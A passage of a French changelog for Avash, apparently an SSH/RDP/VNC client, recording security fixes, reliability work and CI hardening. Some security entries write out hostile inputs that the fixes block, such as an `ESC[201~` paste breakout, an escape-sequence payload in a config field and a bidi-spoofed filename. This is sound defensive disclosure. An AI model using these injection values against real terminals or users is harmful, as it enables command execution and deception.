  pour le sidecar, bloquants comme tout clippy, et une garde de `check.sh`
  vérifie qu'ils le restent. Aucun changement de comportement.

## [0.13.0] - 2026-09-12

### Sécurité

- **Un texte collé ne peut plus refermer le collage protégé et exécuter une
  commande.** Le collage encadre le texte des marqueurs du bracketed paste pour
  que le shell distant attende une validation. Un presse-papiers qui contenait
  lui-même `ESC[201~` refermait ce bloc, et le retour chariot suivant exécutait
  ce qui venait après, même sur un shell protégé, pendant que la modale
  annonçait sagement « Coller 3 lignes ? ». Le collage retire désormais tous les
  caractères de contrôle sauf tabulation, retour chariot et saut de ligne. Maj+Inser,
  Ctrl+Inser, le clic du milieu et le menu du navigateur passent par la même
  confirmation que Ctrl+Maj+V au lieu d'aller droit au terminal. Le même motif
  est retiré des snippets (`terminal_payload`).
- **Les marqueurs `@revoked` et `@cert-authority` sont reconnus sur un
  `known_hosts` haché.** Avec `HashKnownHosts yes`, défaut de Debian et d'Ubuntu,
  `ssh-keygen -H` hache aussi les lignes marquées. Avash ne comparait qu'un nom
  d'hôte en clair : une clé révoquée passait pour un premier contact et était
  réapprise. Le condensat HMAC-SHA1 est maintenant vérifié pour `hôte` et
  `[hôte]:port`, et une ligne marquée illisible bloque la connexion.
- **Un mot de passe à saut de ligne est refusé avant d'être mémorisé.** Écrit tel
  quel dans le protocole du processus de bureau distant, il y injectait des
  lignes. Le trousseau refuse désormais tout secret contenant `\n`, `\r` ou un
  octet nul.
- **Les écritures de configuration ne suivent plus un lien symbolique posé à la
  place du fichier temporaire.** Le temporaire avait un nom prévisible (numéro de
  processus et compteur) et s'ouvrait en suivant un lien : dans un répertoire
  partagé, par exemple pour l'export du diagnostic, un autre compte pouvait faire
  écraser un fichier de la victime. Le nom est désormais aléatoire et le fichier
  créé en exclusivité.
- **Au premier contact sur un profil neuf, `~/.ssh` naît en 0700 et
  `known_hosts` en 0600.** La bibliothèque SSH les créait avec le masque par
  défaut, lisibles par les autres comptes, contrairement à ce que promet
  SECURITY.md.
- **Les mots de passe sont effacés de la mémoire à leur libération.** Ils
  vivaient dans des chaînes ordinaires, clonées puis relâchées sans effacement :
  un vidage mémoire conservé par systemd-coredump pouvait en garder la trace.
- **Un mot de passe RDP ou VNC à saut de ligne ne peut plus faire désigner un
  fichier que l'utilisateur n'a jamais choisi.** Le protocole d'entrée du
  processus de bureau distant lit une ligne pour le mot de passe puis des
  lignes `AUTORISE <chemin>` : un mot de passe piégé injectait ses propres
  désignations, ce que `choix_locaux` avait justement été construit pour
  empêcher. Refusé dès l'écriture (cœur) et avant tout lancement du processus
  (interface).
- **Le dossier partagé d'un bureau distant se choisit par la boîte native, plus
  par un champ texte libre.** Un script dans la page pouvait jusque-là faire
  partager n'importe quel dossier existant (le répertoire personnel compris) en
  lecture, écriture et suppression. Le champ est désormais en lecture seule,
  rempli par un bouton « Choisir… » qui appelle la désignation native, avec un
  bouton pour la retirer.
- **L'export du diagnostic ouvre sa propre boîte « Enregistrer sous ».** Il
  acceptait un chemin absolu quelconque venu de la page et remplaçait la cible
  sans confirmation ; il ouvre désormais lui-même la boîte native.
- **Le téléchargement SFTP n'accepte plus un chemin local imposé par la
  page**, un paramètre qu'aucun appel du front n'utilise et qui permettait
  d'écrire un fichier reçu du serveur n'importe où sur le disque.
- **La barrière de contenu de la page est resserrée.** La politique de
  sécurité du contenu ferme désormais `base-uri`, `form-action` et `frame-src`,
  et ne cite plus `ws://localhost` (le front ne joint que `127.0.0.1`) ; les
  capacités accordées à la page se limitent à ce qu'elle utilise réellement
  (plus de boîtes de fichiers ni d'inspecteur accessibles depuis un script).
- **Un flux ZGFX ou une image RemoteFX Progressive hostile ne peut plus faire
  gonfler la mémoire du processus de bureau distant à plusieurs gigaoctets**
  pour quelques centaines de kilooctets reçus : la somme d'un message
  multi-segments est désormais plafonnée avant décompression, et le chemin
  progressif applique le même budget que le reste du canal graphique.
- **Le repli vers les suites TLS héritées n'accepte plus, sans le dire, un
  protocole antérieur à TLS 1.2.** L'utilisateur consent à d'anciennes suites,
  pas à un protocole plus ancien : Windows Server 2012 R2, le cas visé, parle
  TLS 1.2.
- **Le mot de passe du processus de bureau distant ne s'accepte plus en
  argument de ligne de commande** (`-p`/`--password`), lisible dans la liste
  des processus ; il ne se lit plus que sur l'entrée standard.
- **Un hôte ou un utilisateur qui ressemble à une option de ligne de commande
  ne peut plus être pris pour un drapeau.** Le mini-parseur du processus de
  bureau distant confondait valeurs et drapeaux selon leur position ; un
  utilisateur nommé `--sans-nla` faisait renoncer à NLA sans consentement.
- **Le canal local du processus de bureau distant n'admet plus une page
  servie par un autre service du poste** (`http://localhost`) dans le binaire
  publié ; cette exception ne reste ouverte qu'en développement.

### Terminal, SSH et SFTP

- **Une connexion SSH qui ne répond pas échoue au bout de 30 secondes, par
  maillon.** Rien ne bornait l'établissement : un hôte derrière un pare-feu qui
  jette les paquets laissait l'onglet sur « connexion en cours » deux minutes, et
  un service qui accepte la connexion sans jamais parler, pour toujours. Chaque
  étape (TCP, bannière et échange de clés, authentification, canal d'un rebond)
  a désormais son échéance, le message nomme `hôte:port` et l'étape en cause, et
  `AVASH_SSH_DELAI` la règle. Un agent SSH muet ne fige plus l'ouverture (3 s).
- **Les frappes, Ctrl+C compris, passent même quand la sortie sature.** Quand le
  terminal recevait plus vite qu'il n'affichait, la boucle du canal SSH attendait
  pour livrer la sortie et n'écoutait plus le clavier : pendant le `cat` d'un gros
  fichier, Ctrl+C restait sans effet jusqu'à la fin.
- **Les dossiers de petits fichiers ne se transfèrent plus un par un.** Chaque
  petit fichier coûtait cinq allers-retours strictement séquentiels : mille
  fichiers de 4 Kio à 30 ms d'aller-retour prenaient deux minutes et demie, quel
  que soit le débit. Quatre fichiers sont désormais en vol, en téléchargement, en
  envoi et en copie d'hôte à hôte, et un petit fichier lit ses attributs une fois
  au lieu de deux. Une erreur arrête proprement les autres fichiers, sans laisser
  de partiel.
- **Arrêter un tunnel libère aussitôt son port local.** La fermeture n'attendait
  pas la fin de la tâche d'écoute : relancer le tunnel juste après échouait sur
  « adresse déjà utilisée ». Pendant l'ouverture d'un tunnel, le bouton devient
  « Annuler ».
- **La file des transferts SFTP ne se reconstruit plus à chaque progression.**
  Elle était refaite toutes les 80 ms : le bouton « Annuler » disparaissait sous
  le focus et sous le clic, au point de manquer l'annulation d'un transfert
  rapide. Seuls le texte et la barre de la ligne concernée bougent désormais. La
  navigation au clavier dans un dossier de dix mille entrées ne touche plus que
  deux entrées par flèche.
- **Un `~/.ssh/config` illisible n'est plus confondu avec une configuration
  vide.** Absent, il donne une liste vide ; illisible (droits, encodage), une
  erreur qui dit pourquoi. Des `Include` qui s'incluent mutuellement par motif ne
  figent plus la liste des hôtes : chaque fichier est lu une fois, 256 au plus.
- **Petites justesses.** Une énumération des ports série qui échoue le dit au
  lieu d'annoncer « aucun port ». Une clé privée en 400 ou 700 ne déclenche plus
  d'avertissement de droits : OpenSSH ne refuse que si le groupe ou les autres y
  ont accès. Déployer un `.pub` au texte accentué rend une erreur au lieu de
  faire tomber la commande. L'échec de la mémorisation du mot de passe d'un
  tunnel est signalé, comme une progression SFTP indisponible. L'enregistrement
  asciicast ne fait plus un appel système par bloc reçu.

### Bureau distant

- **La pastille d'un bureau RDP ou VNC s'éteint quand le serveur coupe.** Elle
  restait verte tant que l'onglet n'était pas fermé à la main, un faux
  « connecté » exactement contraire au cap du projet. Le titre de fenêtre ne
  nomme plus non plus un bureau fermé.
- **Une reprise ou une redirection en cours de session se voit désormais.**
  Le sidecar l'annonce (message `[23]`), l'onglet repasse en connexion avec
  « Reprise de la connexion… » au lieu d'un canevas noir sans un mot pendant
  jusqu'à trente-cinq secondes.
- **Le presse-papiers d'un bureau distant en arrière-plan n'écrase plus celui
  du poste pendant qu'on travaille ailleurs** : il n'est appliqué qu'au retour
  sur son onglet.
- **Le lecteur partagé résiste à un serveur hostile.** Il refuse désormais
  d'ouvrir plus de 512 fichiers ou dossiers à la fois (au lieu de vider les
  descripteurs du processus), ne remplace plus un fichier apparu entre-temps
  au même nom, refuse une position ou une fin de fichier au-delà de l'espace
  disque libre, un motif d'énumération démesuré, les noms réservés de Windows
  et une fin de nom par un point ou une espace, et ne laisse plus supprimer le
  dossier partagé lui-même. Un fichier reçu par le presse-papiers ne peut plus
  écraser un fichier apparu pendant le transfert.
  Un texte copié depuis un bureau VNC est désormais borné avant d'être relayé
  à l'interface, comme il l'était déjà en RDP.
- **Fermer l'onglet pendant l'établissement d'un bureau distant est reconnu
  comme une annulation**, plus comme un échec de connexion générique.
- **Un bureau en cours de connexion affiche « Connexion à … »** avec un
  bouton Annuler, plutôt qu'un rectangle noir.
- **Les liens du terminal (`OSC 8`) s'ouvrent par le même chemin que les
  autres**, vers le navigateur du système, plutôt que par la boîte de
  confirmation intégrée au terminal.

### Interface

- **L'application publiée écrit désormais un journal**
  (`~/.config/avash/journal/avash.log`, borné à deux fichiers d'un mégaoctet,
  jamais de secret). Un rapport « l'onglet est resté figé » était jusque-là
  invérifiable ; les dernières lignes du journal rejoignent l'export du
  diagnostic.
- **Un trousseau de mots de passe verrouillé ou indisponible ne fige plus la
  fenêtre.** Les commandes qui l'interrogent, comme celles qui lancent un
  processus externe, s'exécutent désormais hors du fil qui dessine
  l'interface ; le mainteneur est prévenu une fois par lancement plutôt que de
  voir chaque connexion redemander un mot de passe « sans raison ».
- **Une panique isolée dans une commande ne condamne plus toutes les
  suivantes.** Les verrous partagés de l'état de l'application se
  récupèrent désormais même après avoir été laissés dans un état incohérent.
- **Un échec au lancement (WebView2 absent, WebKitGTK cassé) se dit
  clairement** au lieu de disparaître silencieusement, surtout sensible sous
  Windows en version publiée.
- **La barre latérale ne se reconstruit plus à chaque changement d'état.**
  Elle recréait jusqu'à toutes ses lignes et leurs écouteurs à l'ouverture
  d'une session, au changement d'onglet ou à la réception du logo d'un
  système : sur un grand parc, cela perdait le focus et le défilement, et
  pouvait faire tomber un double-clic dans le vide pendant qu'une session
  s'ouvrait. Seules les lignes concernées sont désormais mises à jour.
- **Dans un terminal, Ctrl+B et Ctrl+K sont laissés au shell distant**
  (préfixe tmux, effacement readline) ; le panneau SFTP et la palette de
  commandes s'y ouvrent par Ctrl+Maj+B et Ctrl+Maj+K. Ctrl+Tab, Ctrl+W et
  Ctrl+1 à Ctrl+9 ne partent plus au shell avant d'agir.
- **Fermer un onglet vivant (croix ou Ctrl+W) demande confirmation**, comme
  toutes les autres actions destructrices de l'application ; un réglage
  « Ne plus demander » est disponible dans la palette.
- **Le flux du terminal est désormais régulé entre le cœur et la fenêtre** :
  chaque tranche de sortie est accusée par le front avant l'envoi de la
  suivante, pour qu'un débit massif (un gros fichier affiché d'un coup) ne
  fasse plus grossir la file d'attente de la fenêtre sans limite ni retarder
  un Ctrl+C.
- **Petites justesses de l'interface.** Les quatre écoutes d'événements posées
  au démarrage partent désormais en parallèle. La police grasse du terminal ne
  charge plus qu'à la première session ouverte, et la police régulière est
  préchargée. Les ascenseurs suivent le thème clair et le curseur ne clignote
  plus si le système demande moins d'animations. La navigation au clavier
  dans un dossier SFTP de dix mille entrées ne coûte plus proportionnellement
  à sa taille, et le tri des noms de fichiers place « fichier2 » avant
  « fichier10 ». La croix de fermeture d'un onglet et les pastilles de dossier
  sont plus grandes et visibles au repos.

### Chaîne d'intégration et garde-fous

- **La clé qui signe les mises à jour n'entre plus dans l'environnement du
  build.** `cargo tauri build` exécute le code de chaque dépendance
  (`beforeBuildCommand`, `build.rs`, macros procédurales), qui aurait lu la clé
  d'un simple `std::env::var` : une seule dépendance compromise suffisait à signer
  une mise à jour que tous les postes installés accepteraient. Les bundles sont
  désormais construits sans aucun secret, et un job `signer`, qui ne compile ni
  n'installe rien, signe les cinq artefacts de mise à jour. `signer` et `publier`
  tournent dans l'environnement GitHub `release`, qui peut exiger l'approbation
  du mainteneur. L'archive macOS de mise à jour est reproduite à l'identique par
  `scripts/archiver-app-macos.sh`.
- **Toutes les commandes cargo des chaînes, de `check.sh` et du hook sont en
  `--locked`, et les outils en version exacte.** Sans `--locked`, cargo pouvait
  réécrire `Cargo.lock` sur l'exécuteur, et le SBOM attesté décrivait un autre
  graphe que celui livré. tauri-cli 2.11.4, cargo-audit, cargo-deny,
  tauri-driver, cargo-fuzz, cargo-llvm-cov, cargo-mutants et gitleaks sont
  épinglés.
- **Provenance vérifiée avant winget.** `winget-manifeste.sh` télécharge
  l'installeur, vérifie son attestation Sigstore et calcule lui-même l'empreinte ;
  `SHA256SUMS` est désormais attesté comme les binaires. `flathub-sources.sh`
  exécute un générateur épinglé et confronte sa sortie aux verrous.
- **Moins de jetons exposés, moins de faux verdicts.** Aucun checkout ne garde le
  jeton GitHub dans `.git/config` ; `@claude` ne répond qu'aux auteurs du dépôt et
  la revue automatique ignore les PR de fork. L'audit du processus RDP rend le
  même résultat quel que soit le dossier d'où on le lance, et `npm-audit.sh`
  décide sur le rapport JSON au lieu de prendre un avis de sécurité pour une
  panne du registre. Quinze nouveaux gardes dans `scripts/tests/` verrouillent
  ces règles.

### Validation

- Après acceptation du TLS hérité, une coupure remontée par SecureTransport
  sous macOS reçoit le diagnostic de la seconde tentative, même si son message
  système est traduit. Le code Apple est reconnu uniquement dans une erreur
  native-tls ; certificat, NLA et accord utilisateur conservent leurs contrôles.
  Un test local au backend macOS exerce cette coupure réelle ; le scénario E2E
  conserve ses assertions et affiche désormais le dernier texte reçu en cas d'échec.
- Le job macOS construit et embarque le vrai processus RDP avant l'interface :
  le scénario de TLS hérité ne reçoit plus un fichier vide à la place du
  programme qu'il doit lancer. Les deux scénarios restent exécutés.
- La durée du test d'enregistrement s'exprime en heures pour passer Clippy 1.97.
  L'exemption ciblée `unused_async_trait_impl`, nécessaire aux signatures de trait
  imposées depuis Clippy 1.98, est conservée ; le contrôle des clés SSH ne change pas.

### Distribution

- Les ressources des polices embarquées incluent les notices des jeux de glyphes
  Nerd Fonts réellement conservés et leurs sources épinglées. La notice Meslo
  seule ne décrivait pas ces composants ; les deux fichiers WOFF2 restent identiques.

## [0.12.2] - 2026-09-12

### Bureau distant

- **La pastille verte de la barre latérale s'allume dès la connexion d'un
  bureau RDP ou VNC.** Le correctif de la 0.12.1 posait le bon nom d'onglet
  mais la pastille restait éteinte : le message « connecté » du processus RDP
  mettait à jour la pastille de l'onglet sans redessiner la barre, qui la
  calcule depuis les sessions ouvertes. Il fallait encore fermer l'onglet et
  rouvrir depuis la liste. La barre est désormais redessinée à la connexion.
- **Le repli TLS hérité est proposé aussi quand macOS signale la coupure à sa
  façon.** La détection de coupure ne connaissait pas l'`os error 54` de macOS ;
  contre un serveur qui coupe pendant la poignée TLS, le marqueur ne partait
  pas et l'interface ne proposait rien. Trouvé sur le job macOS de la chaîne, que le
  scénario bout en bout couvre désormais de façon robuste à la segmentation
  TCP (le faux serveur accumule la requête avant de répondre).


## [0.12.1] - 2026-09-11

### Bureau distant

- **Un bureau RDP enregistré depuis la connexion directe est reconnu dès
  l'ouverture.** L'onglet s'intitulait « utilisateur@adresse » au lieu du nom
  saisi, et la ligne de la barre latérale restait sans pastille verte ; il
  fallait fermer l'onglet et rouvrir depuis la liste. L'ouverture partait sans
  l'identifiant ni le nom du bureau que l'enregistrement venait de rendre. Le
  scénario bout en bout « enregistrer puis se connecter » couvre désormais les
  bureaux RDP et VNC, et exige la pastille pour l'hôte SSH aussi ; le port
  série n'a pas d'enregistrement depuis ce volet.

## [0.12.0] - 2026-09-11

### Bureau distant

- **Les Windows Server 2012 R2 et antérieurs sont joignables.** Ces systèmes
  n'ont aucune suite TLS ECDHE avec AES-GCM ; rustls, la pile du processus
  RDP, n'offre que celles-là, et Schannel coupait la connexion par un RST dès le
  ClientHello, sans alerte : « os error 10054 » sous Windows, « rompu pendant
  l'établissement du canal chiffré » sous Linux, depuis des semaines et sans
  cause nommée. Trouvé le 11 septembre 2026 contre une machine 2012 R2 réelle,
  par une matrice de suites après une négociation X.224 correcte. Avash nomme
  désormais la cause et propose, une fois par serveur et sur décision
  explicite, les suites TLS héritées de la pile du système (Schannel,
  SecureTransport, OpenSSL embarquée sous Linux), comme il le fait pour NLA ;
  le choix est retenu par bureau (`tls_herite`). Le canal reste chiffré, NLA
  reste exigé, l'empreinte reste épinglée : seul le choix des suites change.
  Si le serveur coupe aussi avec ces suites, le message renvoie au certificat
  côté serveur au lieu de proposer encore. Un scénario bout en bout rejoue le
  cas avec un faux serveur qui coupe au premier octet TLS.

### Chaîne d'intégration et garde-fous

- **La suite bout en bout tourne sur un Windows dans une autre langue que
  l'anglais.** Le harnais posait les droits du fichier de clés d'administrateur
  du sshd système par nom de compte (`Administrators`) ; sur un Windows 11 en
  français, où le groupe s'appelle « Administrateurs », icacls ne le résolvait
  pas et la suite s'arrêtait avant le premier scénario. Les droits sont posés
  par SID (S-1-5-18 pour SYSTEM, S-1-5-32-544 pour les administrateurs), les
  mêmes dans toutes les langues, et une garde interdit le retour des noms.
  Trouvé le 11 septembre 2026 en rejouant la chaîne dans une machine virtuelle
  Windows 11 française ; les exécuteurs GitHub, en anglais, ne pouvaient pas
  le voir.
- **Le scénario VNC du certificat qui change dit ce qui lui manque.** Il
  appelait `openssl` à cru ; sur un poste sans OpenSSL dans le PATH (les
  exécuteurs GitHub l'ont, un Windows ordinaire non), l'erreur ENOENT portait
  une propriété qui se référence elle-même et WebdriverIO n'arrivait pas à la
  sérialiser : « Converting circular structure to JSON », sans nommer la cause.
  Une aide du harnais cherche `openssl` dans le PATH puis dans Git for
  Windows, et nomme l'outil absent sinon.
- **Le terminateur VeNCrypt du serveur VNC de test n'écoute plus que sur la
  boucle locale.** Il s'ouvrait sur toutes les interfaces : sur un Windows, la
  suite bout en bout faisait surgir l'invite du pare-feu au milieu des
  scénarios, et un serveur de test n'a rien à faire sur le réseau. Le port RFB
  en clair, lui, reste sur toutes les interfaces : `rustvncserver` ne permet pas
  de choisir l'adresse (son `listen` la fige et sa boucle d'acceptation est
  privée) ; à porter le jour où cela gêne.
- **Plus d'avertissement à la compilation sous Windows.** Trois symboles de
  test du cœur et du processus RDP (`apprendre_cle_hote`, `marqueur_bloquant`,
  `sous_delai`, `ouvrir_acces`) et un import de `args.rs` ne servaient qu'à des
  tests ou du code `#[cfg(unix)]` : `cargo check` sous Windows les signalait
  inutilisés à chaque passage. Ils sont conditionnés à Unix comme leurs
  usages.
- **Sur GitLab, la conformité passe après la suite bout en bout.** Depuis que la
  suite attend les jobs Rust, elle se retrouvait à côté de la conformité, dont
  les conteneurs xrdp saturent le poste qui sert d'exécuteur : une session SSH
  « jamais live » en vingt secondes, deux fois sur quatre pipelines, jamais sur
  GitHub ni sur le poste au repos. Les deux jobs se suivent désormais.
- **Les caches GitLab maigrissent et cessent de s'écraser.** Le job rust
  passait 21 minutes à archiver un `target` de 19 Go pour 5 minutes de
  vérifications, la suite bout en bout 24 minutes à réarchiver le même sans y
  avoir rien ajouté, et deux jobs qui archivaient la même clé en parallèle se
  l'écrasaient tour à tour : le processus RDP repartait à froid à chaque
  pipeline. Chaque clé n'a plus qu'un job qui l'archive, les autres ne font que
  restaurer, les archives sont au niveau de compression le plus rapide (le
  disque l'est déjà), les trois emplacements parallèles de l'exécuteur
  partagent un seul cache, et `scripts/balayer-cibles.sh` retire d'un `target`
  les unités que cargo n'énumère plus (47 Go sur le poste le jour même).
- **Les paquets portés construisent dans un seul répertoire.** Les sept paquets
  IronRDP et vnc-rs du processus RDP avaient chacun leur `target`, jamais mis en
  cache (sept constructions à froid par pipeline) ; ils construisent dans
  `rdp-sidecar/target/portes`, l'ironrdp-server porté dans
  `test-rdp-server/target/portes`, avec le cache de leur hôte.
- **L'aléa E2E `vue-partagee` (« session 2 jamais live ») est corrigé à la
  source.** La liste des hôtes se reconstruit entièrement (`innerHTML = ""`) à
  chaque changement d'état de session, à l'arrivée du logo d'OS distant et au
  changement d'onglet : trois rendus se pressent autour d'une ouverture. Le
  second double-clic du scénario tombait sur une ligne détachée par un de ces
  rendus, et sous WebKitWebDriver un double-clic sur un nœud détaché ne lève pas
  et n'ouvre rien : la seconde session ne démarrait jamais. Reproduit dans un
  conteneur identique à l'exécuteur (un échec sur quatre passages) et prouvé par
  une trace instrumentée du binaire (aucun `openSession` pour la seconde
  session). `doubleCliquerHote` vérifie désormais l'effet du geste, un onglet de
  plus, et re-trouve la ligne puis recommence si le clic est tombé dans le vide,
  comme le faisait déjà le chemin embarqué.

## [0.11.1] - 2026-09-10

### Corrigé

- **Une offre de fichiers au bureau distant n'est plus refusée quand sa
  désignation est encore en route.** Le parent annonce le chemin désigné sur
  l'entrée standard du processus RDP juste avant que le front n'envoie l'offre
  par le WebSocket ; les deux arrivent par des fils différents, et sur un
  exécuteur chargé (chaîne GitLab, première exécution de la 0.11.0) l'offre a
  été traitée la première et le fichier légitime refusé comme non désigné. Le
  processus attend désormais jusqu'à deux secondes une désignation absente avant
  de refuser : la ligne est déjà dans le tube et se lit en microsecondes, seul
  un chemin inventé par un script attend ce délai pour rien.
- **Le serveur RDP de test ne perd plus ses en-têtes RemoteFX, et les scénarios
  RDP cessent de rougir par intermittence.** Les aléas vus sur les deux chaînes
  (« no RFX channel found » côté client, sur `rdp.spec`, `onglets-mixtes`,
  `rdp-reconnect`) n'étaient pas des aléas : dans le paquet `ironrdp-server`
  porté, l'encodeur RemoteFX consommait ses en-têtes (Sync, Context, Channels)
  au premier essai d'encodage, et repartait sans eux quand ce premier essai
  manquait de tampon, ce qu'une petite région suffit à provoquer (pavage en
  tuiles de 64 × 64). Le client n'ayant jamais reçu la liste des canaux, la
  session mourait à sa première trame. Reproduit hors de l'application par un
  harnais qui enchaîne les connexions sous charge, corrigé à la source, et le
  message du client nomme désormais la cause au lieu de « no RFX channel found
  ».

### Chaîne d'intégration et garde-fous

- **Onze montées de version Dependabot traitées en lot, majeures comprises.**
  `actions/cache` et `actions/cache/restore` passent de 4.2.3 à 6.1.0 (exécution
  sur Node 24, exécuteur GitHub 2.327.1 au minimum : les exécuteurs hébergés le
  sont ; aucune clé de cache ne change), `claude-code-action` 1.0.217,
  `taiki-e/install-action` 2.87.7, l'image `rust:1-bookworm` de la chaîne GitLab
  sur son nouveau digest, `dirs` 7 dans le cœur comme dans le processus RDP (sa
  seule rupture, `preference_dir` sous Windows, n'est appelée nulle part),
  `tauri-plugin-wdio-webdriver` 1.4.0, `tokio-rustls` 0.26.5, et `@wdio/cli`,
  `@wdio/local-runner` et `@wdio/mocha-framework` 9.31.6 pour la suite bout en
  bout, rejouée en entier à chaque fois.
- **La chaîne GitLab est de nouveau verte.** Elle rougissait à chaque pipeline
  depuis le 8 septembre sur un test du processus RDP : l'exécuteur y tourne en
  root, que `CAP_DAC_OVERRIDE` laisse écrire un fichier en 0444, et l'assertion
  « GENERIC_WRITE refusé sur un 0444 » ne portait pas la réserve que le cas 0000
  voisin avait déjà. Elle a rougi une seconde fois sur un test du front qui
  cherchait la règle `display: contents` par une expression rationnelle rejouée
  à chaque accolade du fichier : une seconde ici, près de six sur cet exécuteur,
  au-delà des cinq que vitest accorde. Le test parcourt désormais les blocs CSS
  en temps linéaire (177 ms). Une troisième fois enfin par le job Rust, tué à la
  limite d'une heure alors que son script était vert en vingt-quatre minutes :
  l'archivage du cache `target`, 83 000 fichiers gonflés d'artefacts
  incrémentaux inutiles en intégration continue, dépassait les vingt-cinq
  minutes. `CARGO_INCREMENTAL=0` sur toute la chaîne, et le job Rust dispose de
  quatre-vingt-dix minutes.
- **Les tests du paquet `ironrdp-server` porté s'exécutent enfin.** Son `[lib]`
  portait `test = false`, hérité de l'amont, comme les paquets du sidecar avant
  le 8 septembre : ses onze tests, dont ceux de l'autodétection réseau, ne
  tournaient nulle part. `check.sh` et les deux chaînes les jouent.
- **`check.sh` dit où va son temps.** Chaque étape affiche sa durée dès qu'elle
  dépasse la seconde, et la porte son total : on savait qu'elle prenait un quart
  d'heure sans savoir où.
- **Les paquets portés sont comparés à l'amont chaque semaine.** Dependabot ne
  voit que les dépendances déclarées, jamais un répertoire `vendor/` : un job du
  workflow Qualité (`scripts/portes-amont.sh`) rougit dès qu'un paquet porté est
  en retard sur crates.io, pour que la fusion des correctifs amont sur les
  nôtres soit une décision datée. Relevé du jour : les huit paquets portés sont
  à la version amont courante.
- **Chaque scénario bout en bout a son port de serveur de test.** Deux scénarios
  RDP lançaient leur serveur sur 33896, trois autres sur 33897, l'un juste après
  l'autre ; le `after` du premier envoie SIGTERM sans attendre, le serveur
  suivant trouvait le port encore pris et s'arrêtait, et le scénario expirait
  sur « port pas prêt à temps ». Un port par scénario, et un contrôle interdit
  le partage.
- **Sur GitLab, la suite bout en bout attend les jobs Rust.** L'exécuteur est un
  poste de travail, pas une ferme : lancée dès le front, la suite partageait le
  processeur avec deux compilations release et rougissait sur des délais réels
  (serveur prêt, session SSH vivante). Elle passe après `rust` et
  `processus-rdp`, caches chauds, machine calme ; `front` reste requis pour son
  artefact `web/dist`.

## [0.11.0] - 2026-09-09

### Sécurité

- **Une invite du serveur SSH ne peut plus forger un marqueur interne ni piloter
  le terminal.** Le cœur et l'interface se parlent par des marqueurs `[AVASH_…]`
  glissés dans les messages d'erreur : `[AVASH_HOST_KEY_CHANGED]` déclenche la
  proposition d'oublier la clé d'hôte mémorisée. Or le texte d'une invite
  `keyboard-interactive` à laquelle le cœur ne sait pas répondre était recopié
  tel quel dans ce même message, et l'interface ne testait que la présence de la
  sous-chaîne. Un serveur hostile pouvait donc écrire le marqueur lui-même et
  faire effacer la confiance accordée à un hôte sain ; le même texte atteignait
  xterm.js sans filtre, séquences ANSI comprises : effacer l'écran, remonter le
  curseur sur l'alerte affichée juste au-dessus, imiter une invite locale de mot
  de passe. Le cœur neutralise désormais tout texte venu d'en face à l'entrée
  (`texte_distant_sur` : caractères de contrôle, marqueurs internes, longueur
  bornée), et l'interface filtre une seconde fois avant d'écrire dans le
  terminal ou dans une boîte de dialogue (`nettoyerPourTerminal`,
  `nettoyerMarqueurs`). Le flux du PTY, lui, garde ses séquences : c'est du
  terminal légitime. Un contrôle de bout en bout
  (`scripts/tests/texte-distant-neutralise.sh`) vérifie les deux barrières.
- **Un nom de fichier truqué venu du bureau distant est refusé, et ce qui
  s'affiche ne ment plus.** Un serveur RDP pouvait copier sur son presse-papiers
  un fichier nommé « malware\u202Etxt.exe » : le contrôle Unicode de direction
  inverse ce qui le suit, si bien que la liste proposée avant acceptation
  affichait « malwareexe.txt ». L'utilisateur croyait prendre un fichier texte,
  et le nom écrit sur le disque gardait le piège, dans son gestionnaire de
  fichiers comme partout ailleurs. Rien ne filtrait cela : ni nous, ni
  `sanitize_file_path` d'IronRDP (qui ne voit que les octets nuls et les
  séparateurs), ni le front. Un composant qui porte un contrôle bidirectionnel,
  un invisible sans chasse ou un saut de ligne forcé (U+2028, U+2029, qu'une
  webview ne replie pas contrairement à « \n », et qui coupaient en deux le
  badge des fichiers en cours et la notification d'erreurs) fait désormais
  refuser le fichier, et tout nom affiché neutralise ces caractères. L'antiliant
  et le liant sans chasse restent permis : l'écriture persane et les séquences
  emoji en dépendent.
- **Un champ de `~/.ssh/config` ne peut plus rejouer une séquence de terminal.**
  La validation d'écriture ne refusait que `\n`, `\r`, `\0` et le guillemet ; la
  variante « sans espace » y ajoutait `char::is_whitespace`, qui ignore les
  codes de contrôle C0. Aucun champ n'excluait donc ESC, BEL ni DEL : un export
  PuTTY hostile portant `HostName=srv\x1b]0;PWNED\x07` passait l'import et
  s'écrivait tel quel dans `~/.ssh/config` (`render_host_block` ne fait qu'un
  `trim`). La séquence repartait ensuite vers le terminal sans que personne
  ouvre le fichier : à chaque `avash list`, et à chaque ouverture d'onglet dans
  l'application, qui écrivait l'étiquette « utilisateur@hôte:port » brute dans
  xterm.js : titre de fenêtre réécrit, presse-papiers manipulé par OSC 52,
  réponse d'une requête d'état réinjectée comme une frappe sur certains
  émulateurs. `validate_config_value` et `validate_alias` refusent maintenant
  tout caractère de contrôle, tabulation comprise ; les noms de dossiers suivent
  la même règle. Et parce que durcir la seule écriture d'Avash ne protège pas
  d'un fichier déjà piégé par un autre outil, tout ce qui est relu de
  `~/.ssh/config` est neutralisé avant affichage, côté CLI comme côté
  application. En contrepartie, une valeur jusqu'ici acceptée peut désormais
  être refusée à l'enregistrement, avec le point de code fautif dans le message.
  L'espace redevient au passage tolérée **entre** les maillons d'un `ProxyJump`
  (« bastion, relais:2200 », la forme canonique) : la refuser sur la chaîne
  entière rendait impossible de réenregistrer un hôte déjà noté ainsi, même
  pour n'en changer qu'un tag.
- **Un fichier reçu du bureau distant ne peut plus être écrit hors du dossier de
  réception par un lien symbolique.** La réception CLIPRDR validait chaque
  composant du chemin (pas de `..`, pas de séparateur, pas de nom réservé) puis
  vérifiait, lexicalement, que le résultat restait sous le dossier de réception
  : un contrôle toujours vrai, aveugle à un sous-dossier déjà remplacé par un
  lien pointant ailleurs, ou à un nom de fichier qui était lui-même un lien
  cassé vers un chemin choisi. `create_dir_all` traversait le lien sans
  broncher, et un fichier au contenu choisi par le serveur se retrouvait par
  exemple dans `~/.ssh`. Le parent est désormais créé composant par composant,
  en refusant tout élément préexistant qui n'est pas un vrai dossier, et un nom
  occupé par un lien, même cassé, compte comme pris. Le lecteur RDPDR s'en
  protégeait déjà ; les deux chemins de réception sont maintenant au même
  niveau.
- **Un serveur VNC qui refuse le mot de passe ne peut plus faire gonfler la
  mémoire du client.** Après un refus d'authentification, le client lisait la «
  raison » jusqu'à la fermeture de la connexion, sans borne ni égard pour la
  longueur que le protocole annonce : un serveur hostile pouvait garder la
  connexion ouverte et déverser des centaines de mégaoctets, tous empilés en
  mémoire pour un simple mot de passe faux. La raison se lit désormais sur la
